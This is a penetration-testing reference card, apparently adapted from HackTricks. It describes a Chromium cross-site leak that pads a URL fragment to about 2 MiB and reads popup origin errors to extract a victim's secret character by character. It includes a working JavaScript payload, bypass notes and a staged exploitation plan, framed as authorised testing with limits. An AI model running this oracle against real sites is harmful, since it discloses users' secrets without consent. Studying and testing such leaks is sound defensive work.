# URL Max Length - Client Side (XS-Leak)

`pentesting-web/xs-search/url-max-length-client-side.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xs-search/url-max-length-client-side.md)

> A Chromium XS-Leak abusing the 2 MiB kMaxURLChars limit: a fragment-padded credentialed top-level navigation whose hit/miss paths differ in final URL length either commits cross-origin (origin read throws) or gets blocked to a readable about:blank, yielding a one-bit secret oracle.

## Fire when you see (fingerprints)
- Target is Chromium-based (behavior is Chromium-specific; kMaxURLChars = 2*1024*1024 = 2,097,152)
- A credentialed top-level GET whose hit vs miss produces final URLs of DIFFERENT length (state-dependent redirect/path/query growth)
- SameSite=Lax cookies that ride a top-level navigation
- Redirect Location has NO fragment of its own (so the attacker's inherited fragment padding survives)
- Search/lookup endpoints that reflect secret-dependent data into a redirect destination


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm all four gating fingerprints — (a) target is Chromium-based, (b) a credentialed top-level GET whose hit vs miss yields a DIFFERENT final-URL length (state-dependent redirect/path/query growth), (c) `SameSite=Lax`/None cookies ride the top-level nav, (d) the redirect `Location` has NO fragment of its own · *expect:* all four hold · *→* pass: P1 · fail: any missing (esp. Location carries its own fragment) → primitive broken, stop.
- [P0.2] use a controlled victim account holding the target secret; attacker page with `window.open`; proxy on; baseline the serialized hit-URL vs miss-URL lengths in the exact Chromium build.

**P1 · Surface mapping**
- [P1.1] identify the search/lookup endpoint that reflects secret-dependent data into a redirect destination (the length-changing sink) and confirm the secret is character-extractable (prefix-guessable charset).

**P2 · Detection probes**
- [P2.1] *trigger:* length-delta sink from P1 · *do:* fire a KNOWN-hit and a KNOWN-miss query through `padBelowLimit` (see Payloads); poll `w.origin` · *expect:* one class → readable survivor (oversized blocked → `about:blank#blocked`), the other → `SecurityError` (committed cross-origin); this fixes the oracle direction for THIS build · *→* pass: P3 · fail: no length delta → not exploitable here, stop.
- [P2.2] *trigger:* direction established · *do:* tune `slack` smaller than the redirect-induced growth so a miss stays under `kMaxURLChars` (2,097,152) and a hit crosses it · *expect:* clean separation between the two controls · *→* pass: P3 · fail: re-size and repeat.

**P3 · Confirmation**
- [P3.1] *do:* repeat the calibrated known-hit vs known-miss ≥3 runs with positive+negative controls; discard the first readable state (the fresh popup is readable BEFORE its nav commits) · *expect:* a stable, reproducible one-bit split (survivor vs `SecurityError`) across runs · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] Extract ONE secret character — run the elimination oracle across the charset for the first unknown position (use the `leak()` loop in Payloads); `SecurityError` candidates are `nope`, the survivor is the hit · *expect:* one character recovered, confirmed over runs. floor: keep concurrency LOW — multiple 2 MiB URLs are memory-heavy; do not destabilize/crash the browser bot (no-DoS floor, applied client-side).
- [P4.2] Extend char-by-char to recover a secret prefix · *expect:* deterministic multi-char extraction. floor: recover just enough to prove the oracle (a few chars) then STOP; if the secret is third-party data, one redacted char proves access — stop.

**P5 · Escalation & chaining**
- [P5.1] full character-by-character extraction of the reflected secret IS the demonstrated ceiling (XS-Leak → secret disclosure). No inherent cross-class chain; if the recovered value is a session/CSRF token, note the pivot to session-hijack/ATO as a SEPARATE finding needing its own proof. pivot: recovered secret is itself an auth credential.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture the exact Chromium build/version, the calibration runs (known hit vs miss), the `padBelowLimit` serialized-length math, per-char oracle results over ≥3 runs with controls, the recovered character(s), and a screen recording/HAR of the `window.open`+`w.origin` behavior. Run the 8-gate; severity = demonstrated ceiling (one-bit oracle + N chars recovered — do not claim full-token ATO without the chain). Note browser-specificity: Firefox/WebKit/WebView must be measured separately and do not inherit this result.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control + the Chromium build + the endpoint's length-delta shape; evidence ref to this card's `## Live results` + engagement memory. Refutations first-class — a `Location` that carries its own fragment, or equal hit/miss lengths, kills the primitive; log the build it died on.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** on the operator's OWN victim account holding a planted secret, a clean-context validator first calibrates known-hit vs known-miss in the exact Chromium build, then observes a **stable 1-bit split over ≥5 reps** on `window.open(...)` + polled `w.origin`: the HIT class stays a readable survivor (oversized redirect blocked → `about:blank#blocked`) while the MISS class throws `SecurityError` (cross-origin nav committed), discarding the pre-commit initial-doc read. The boolean is the signal; the secret is recovered only by char-by-char elimination, never by reading a cross-origin body.
- **Success shapes:** HIT = secret-dependent redirect grows the serialized final URL past `kMaxURLChars` (2,097,152) → navigation rejected → readable `about:blank#blocked`; MISS = final URL stays under the cap → cross-origin commit → `w.origin` throws. Direction is **fixed per build by calibration** (P2.1), not hard-coded. True negatives / primitive-broken: redirect `Location` carries its own fragment (padding replaced) · equal hit/miss lengths (no delta) · `window.open()` returns `null` · a readable popup that is only the pre-nav initial doc. Firefox/WebKit/embedded-WebView are measured separately and never inherit this result.
- **Benign proof (floor):** own victim account + operator-planted secret; recover just enough characters to prove the oracle (a few), then STOP — no full-secret harvest; keep concurrency LOW (multiple 2 MiB URLs are memory-heavy — never destabilize/crash the browser bot: no client-side DoS).
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: XS-Leak → cross-site char-by-char disclosure of the reflected secret on the controlled account (band per chars recovered); if the leaked value is itself a session/CSRF token, the ATO pivot is a SEPARATE finding needing its own proof — never fold it in here.
- **Fallback:** clean deterministic oracle (stable ≥5-rep survivor-vs-`SecurityError` differential against calibrated positive+negative controls); no LLM-judge.

**Dedup:** per-input · key = {the length-changing credentialed-redirect endpoint (route-template) × the reflected secret-bearing state} — each distinct length-delta sink that leaks is its own fix (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Open window.open(base + candidate + '#' + 'A'.repeat(nearLimit)); poll w.origin
- SecurityError on w.origin => popup committed cross-origin (candidate = 'nope', eliminated)
- Readable origin that persists (beyond the pre-navigation initial doc) => oversized navigation was blocked => candidate possible hit (about:blank#blocked)
- Calibrate the boundary with known hit/miss queries in the exact Chromium build


## Exploitation
- Pad in the FRAGMENT (not sent over HTTP, so no server request-line limit); browser carries the original fragment into a redirect that lacks its own
- Size the padding so a hit's extra redirect growth pushes the final serialized URL just over 2 MiB while a miss stays under
- Retain the popup WindowProxy; use it as an elimination oracle across a charset, char by char
- Count the serialized/canonicalized URL length (percent-encoding changes size); ASCII fragment keeps it predictable


## Escalation
- Character-by-character extraction of a secret reflected into a length-changing redirect (e.g. flag/token prefix)


## Bypasses
- Fragment padding avoids crossing server/proxy request-line length limits since fragments aren't sent in the HTTP request
- SameSite=Lax cookies accompany the top-level nav even though they'd be absent on a cross-site subresource probe


## Payloads
```
function padBelowLimit(base, slack=1){const u=new URL(base);u.hash="";const head=u.href+"#";const count=2*1024*1024-head.length-slack;return head+"A".repeat(count);}
let w = window.open(curr + char + "#" + "A".repeat(2*1024*1024 - curr.length - 2))
try { w.origin } catch { fetch("/?nope="+char); return } // SecurityError = committed cross-origin
```


## Notes
- Elimination oracle: SecurityError => cross-origin commit (nope); readable survivors => possible hits
- Initial popup is readable BEFORE its navigation commits — never classify the first successful read as a hit; use a bounded polling deadline
- Multiple simultaneous 2 MiB URLs are memory-heavy and can destabilize a browser bot -> keep concurrency low, confirm survivors over runs
- Not generic: needs length-changing redirect + inherited fragment + usable popup + Chromium initial-doc-preserving behavior; a Location with its own fragment breaks it; measure Firefox/WebKit/WebView separately


## Related
- xs-search / XS-Leaks README (defenses)
- HackTM CTF 2023 secrets writeup
